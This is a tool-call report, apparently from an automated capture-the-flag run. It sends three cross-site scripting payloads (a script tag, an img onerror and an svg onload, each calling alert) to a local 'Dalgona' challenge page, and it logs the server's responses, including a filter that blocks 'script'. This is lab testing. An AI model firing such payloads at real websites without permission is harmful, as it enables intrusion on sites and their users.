# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Call ID**: 3EOUNW1FOW1zX3t4t6lXLd3HbZZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32811
concurrent: 3
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=<script>alert('XSS')</script>
    /page?name="><img src=x onerror=alert('XSS')>
    /page?name=<svg onload=alert('XSS')>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/3] /page?name=<svg onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [1/3] /page?name=<script>alert('XSS')</script> -> Status: 200, Size: 815 bytes
[info] [2/3] /page?name="><img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2454934090.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=<svg onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #1 ---
Path: /page?name=<script>alert('XSS')</script>
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:04:30 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name="><img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>




[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=<svg onload=alert('XSS')>               0        0         
[info] 1      /page?name=<script>alert('XSS')</script>           200      815       
[info] 2      /page?name="><img src=x onerror=alert('XSS')>      0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
